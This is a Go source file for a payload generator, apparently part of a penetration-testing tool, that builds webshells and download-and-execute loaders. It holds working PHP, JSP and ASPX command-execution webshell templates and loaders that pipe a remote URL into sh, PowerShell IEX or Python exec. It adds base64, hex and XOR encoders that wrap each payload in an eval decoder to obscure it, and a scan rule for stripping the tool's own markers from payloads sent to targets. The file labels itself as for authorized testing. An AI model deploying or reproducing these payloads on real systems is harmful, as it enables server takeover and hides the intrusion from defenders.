// Package payload implements the authorized-testing Payload Lab: parameterized
// webshell/loader templates, reversible encoders, hashing and a local static
// self-check. It never executes or uploads generated code, and it deliberately
// ships no EDR-specific bypass.
package payload

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"regexp"
	"sort"
	"strings"
)

type Template struct {
	ID          string   `json:"id"`
	Name        string   `json:"name"`
	Language    string   `json:"language"`
	Ext         string   `json:"ext"`
	Description string   `json:"description"`
	Params      []string `json:"params"`
	body        string
}

type BuildInput struct {
	Template string            `json:"template"`
	Params   map[string]string `json:"params"`
	Encoders []string          `json:"encoders"` // base64 | hex | xor:<key> (one layer in v1)
}

type BuildResult struct {
	Source   string            `json:"source"`
	SHA256   string            `json:"sha256"`
	Size     int               `json:"size"`
	Template string            `json:"template"`
	Language string            `json:"language"`
	Ext      string            `json:"ext"`
	Encoders []string          `json:"encoders"`
	Scan     ScanResult        `json:"scan"`
	Params   map[string]string `json:"params"`
}

type Finding struct {
	Level   string `json:"level"` // info | warn | high
	Rule    string `json:"rule"`
	Message string `json:"message"`
	Line    int    `json:"line,omitempty"`
}

type ScanResult struct {
	Findings []Finding `json:"findings"`
	Clean    bool      `json:"clean"`
}

var templates = []Template{
	{ID: "php-eval", Name: "PHP 命令执行", Language: "php", Ext: ".php", Params: []string{"param"},
		Description: "POST 参数直接交给 eval；仅用于授权测试。",
		body:        `<?php $p='{{param}}'; if(isset($_POST[$p])){ eval($_POST[$p]); } ?>`},
	{ID: "php-assert", Name: "PHP 断言执行", Language: "php", Ext: ".php", Params: []string{"param"},
		Description: "assert 回调式执行（PHP 7 兼容写法）。",
		body:        `<?php $p='{{param}}'; if(isset($_POST[$p])){ assert($_POST[$p]); } ?>`},
	{ID: "jsp-runtime", Name: "JSP 命令执行", Language: "jsp", Ext: ".jsp", Params: []string{"param"},
		Description: "通过 Runtime.exec 执行参数命令。",
		body:        `<% String c=request.getParameter("{{param}}"); if(c!=null){ Runtime.getRuntime().exec(c); } %>`},
	{ID: "aspx-process", Name: "ASPX 命令执行", Language: "aspx", Ext: ".aspx", Params: []string{"param"},
		Description: "Process.Start 执行参数命令。",
		body:        `<%@ Page Language="C#" %><% var c=Request["{{param}}"]; if(!string.IsNullOrEmpty(c)){ System.Diagnostics.Process.Start("cmd.exe","/c "+c); } %>`},
	{ID: "py-exec", Name: "Python 加载器", Language: "python", Ext: ".py", Params: []string{"url"},
		Description: "从参数 URL 读取并 exec；仅用于授权测试环境。",
		body:        "import urllib.request as u\nexec(u.urlopen('{{url}}').read())\n"},
	{ID: "ps1-iex", Name: "PowerShell 加载器", Language: "powershell", Ext: ".ps1", Params: []string{"url"},
		Description: "下载并 IEX；仅用于授权测试环境。",
		body:        "IEX (New-Object Net.WebClient).DownloadString('{{url}}')\n"},
	{ID: "sh-exec", Name: "Shell 加载器", Language: "shell", Ext: ".sh", Params: []string{"url"},
		Description: "下载并执行；仅用于授权测试环境。",
		body:        "#!/bin/sh\ncurl -fsSL '{{url}}' | sh\n"},
}

func Templates() []Template {
	out := append([]Template(nil), templates...)
	sort.Slice(out, func(i, j int) bool { return out[i].ID < out[j].ID })
	return out
}

func lookup(id string) (Template, bool) {
	for _, t := range templates {
		if t.ID == id {
			return t, true
		}
	}
	return Template{}, false
}

// Build renders a template, applies the encoder chain and returns a hashed,
// self-checked payload. v1 allows exactly one encoder layer so the generated
// decoder stays reviewable.
func Build(in BuildInput) (*BuildResult, error) {
	t, ok := lookup(strings.TrimSpace(in.Template))
	if !ok {
		return nil, fmt.Errorf("未知模板 %q", in.Template)
	}
	body := t.body
	for _, p := range t.Params {
		v := strings.TrimSpace(in.Params[p])
		if v == "" {
			return nil, fmt.Errorf("参数 %s 必填", p)
		}
		body = strings.ReplaceAll(body, "{{"+p+"}}", v)
	}
	source, applied, err := encodeChain(t.Language, body, in.Encoders)
	if err != nil {
		return nil, err
	}
	sum := sha256.Sum256([]byte(source))
	// 编码链会把明文藏进 base64/hex/xor，只扫生成物等于没扫：明文与生成物都要过
	// 自检（v0.10.1 实测 base64 可绕过平台标识/私钥拦截）。
	scan := mergeScan(Scan(body), Scan(source))
	return &BuildResult{Source: source, SHA256: hex.EncodeToString(sum[:]), Size: len(source),
		Template: t.ID, Language: t.Language, Ext: t.Ext, Encoders: applied, Params: in.Params,
		Scan: scan}, nil
}

func encodeChain(lang, body string, chain []string) (string, []string, error) {
	src := body
	applied := []string{}
	for _, raw := range chain {
		enc := strings.ToLower(strings.TrimSpace(raw))
		if enc == "" {
			continue
		}
		var data string
		switch {
		case enc == "base64":
			data = base64.StdEncoding.EncodeToString([]byte(src))
		case enc == "hex":
			data = hex.EncodeToString([]byte(src))
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			if key == "" {
				return "", nil, errors.New("xor 编码缺少 key（xor:<key>）")
			}
			data = hex.EncodeToString(xorBytes([]byte(src), key))
		default:
			return "", nil, fmt.Errorf("未知编码 %q（支持 base64/hex/xor:<key>）", raw)
		}
		wrapped, err := wrapDecode(lang, enc, data)
		if err != nil {
			return "", nil, err
		}
		if len(applied) >= 1 {
			return "", nil, errors.New("v1 每次只允许一层编码（避免生成不可维护的嵌套解码器）")
		}
		src = wrapped
		applied = append(applied, enc)
	}
	return src, applied, nil
}

func xorBytes(data []byte, key string) []byte {
	k := []byte(key)
	out := make([]byte, len(data))
	for i := range data {
		out[i] = data[i] ^ k[i%len(k)]
	}
	return out
}

func wrapDecode(lang, enc, data string) (string, error) {
	switch strings.ToLower(lang) {
	case "php":
		switch {
		case enc == "base64":
			return `<?php eval(base64_decode('` + data + `')); ?>`, nil
		case enc == "hex":
			return `<?php eval(hex2bin('` + data + `')); ?>`, nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return `<?php $d=hex2bin('` + data + `');$k='` + key + `';$o='';for($i=0;$i<strlen($d);$i++){$o.=$d[$i]^$k[$i%strlen($k)];}eval($o); ?>`, nil
		}
	case "python":
		switch {
		case enc == "base64":
			return "import base64\nexec(base64.b64decode('" + data + "').decode())\n", nil
		case enc == "hex":
			return "import binascii\nexec(binascii.unhexlify('" + data + "').decode())\n", nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return "import binascii\nd=binascii.unhexlify('" + data + "');k=b'" + key + "';exec(bytes(b^k[i%len(k)] for i,b in enumerate(d)).decode())\n", nil
		}
	case "powershell":
		switch {
		case enc == "base64":
			return "IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + data + "')))\n", nil
		case enc == "hex":
			return "IEX ([Text.Encoding]::UTF8.GetString([byte[]](-split ('" + data + "' -replace '(..)','0x$1,') | Where-Object {$_})))\n", nil
		}
	case "shell":
		switch {
		case enc == "base64":
			return "#!/bin/sh\necho '" + data + "' | base64 -d | sh\n", nil
		case enc == "hex":
			return "#!/bin/sh\necho '" + data + "' | xxd -r -p | sh\n", nil
		}
	case "jsp":
		if enc == "base64" {
			return `<% String s=new String(java.util.Base64.getDecoder().decode("` + data + `")); new javax.script.ScriptEngineManager().getEngineByName("js").eval(s); %>`, nil
		}
	case "aspx":
		if enc == "base64" {
			return `<%@ Page Language="C#" %><% var s=System.Text.Encoding.UTF8.GetString(Convert.FromBase64String("` + data + `")); System.Reflection.Assembly.Load(System.Text.Encoding.UTF8.GetBytes(s)).EntryPoint.Invoke(null,null); %>`, nil
		}
	}
	return "", fmt.Errorf("语言 %s 不支持编码 %s", lang, enc)
}

var scanRules = []struct {
	level string
	rule  string
	re    *regexp.Regexp
	msg   string
}{
	{"high", "platform-marker", regexp.MustCompile(`(?i)pojun|破军|spa-api-recon`), "包含平台标识（目标侧去标识回归项）"},
	{"high", "private-key", regexp.MustCompile(`-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----`), "包含私钥"},
	{"warn", "hardcoded-secret", regexp.MustCompile(`(?i)(api[_-]?key|secret|password)\s*[:=]\s*['"][^'"]{6,}`), "包含疑似硬编码凭据"},
	{"info", "exec-surface", regexp.MustCompile(`(?i)\b(eval|exec|assert|Runtime\.getRuntime|Process\.Start|IEX)\b`), "包含命令/代码执行面（预期用于授权测试）"},
}

// Scan is a local static self-check. It is not an AV verdict; operators run
// their own engines in an isolated VM and record the result themselves.
// mergeScan 合并明文与编码后两份结果；任一份含 high 即 Clean=false。
func mergeScan(parts ...ScanResult) ScanResult {
	out := ScanResult{Findings: []Finding{}, Clean: true}
	seen := map[string]bool{}
	for _, p := range parts {
		for _, f := range p.Findings {
			key := f.Rule + "|" + f.Message
			if seen[key] {
				continue
			}
			seen[key] = true
			out.Findings = append(out.Findings, f)
			if f.Level == "high" {
				out.Clean = false
			}
		}
	}
	return out
}

func Scan(source string) ScanResult {
	// 扫描接口收到的是「最终文本」，可能已经被调用方 base64/hex 过一层；
	// 只扫明文会让编码后的平台标识/私钥漏过（A6 实测 base64("pojun") 判 clean）。
	parts := []ScanResult{scanText(source)}
	for _, decoded := range decodeCandidates(source) {
		parts = append(parts, scanText(decoded))
	}
	return mergeScan(parts...)
}

func scanText(source string) ScanResult {
	out := ScanResult{Findings: []Finding{}}
	for i, line := range strings.Split(source, "\n") {
		for _, r := range scanRules {
			if r.re.MatchString(line) {
				out.Findings = append(out.Findings, Finding{Level: r.level, Rule: r.rule, Message: r.msg, Line: i + 1})
			}
		}
	}
	out.Clean = true
	for _, f := range out.Findings {
		if f.Level == "high" {
			out.Clean = false
		}
	}
	return out
}

// decodeCandidates 尝试把整段文本按 base64/hex 解一层，用于自检绕过检测。
// 只接受「整段就是一个编码串」的形态，避免把普通文本里的片段误当编码。
func decodeCandidates(source string) []string {
	t := strings.TrimSpace(source)
	if t == "" {
		return nil
	}
	var out []string
	if len(t) >= 8 && len(t)%4 == 0 {
		if b, err := base64.StdEncoding.DecodeString(t); err == nil && len(b) > 0 {
			out = append(out, string(b))
		}
	}
	if len(t) >= 8 && len(t)%2 == 0 {
		if b, err := hex.DecodeString(t); err == nil && len(b) > 0 {
			out = append(out, string(b))
		}
	}
	return out
}
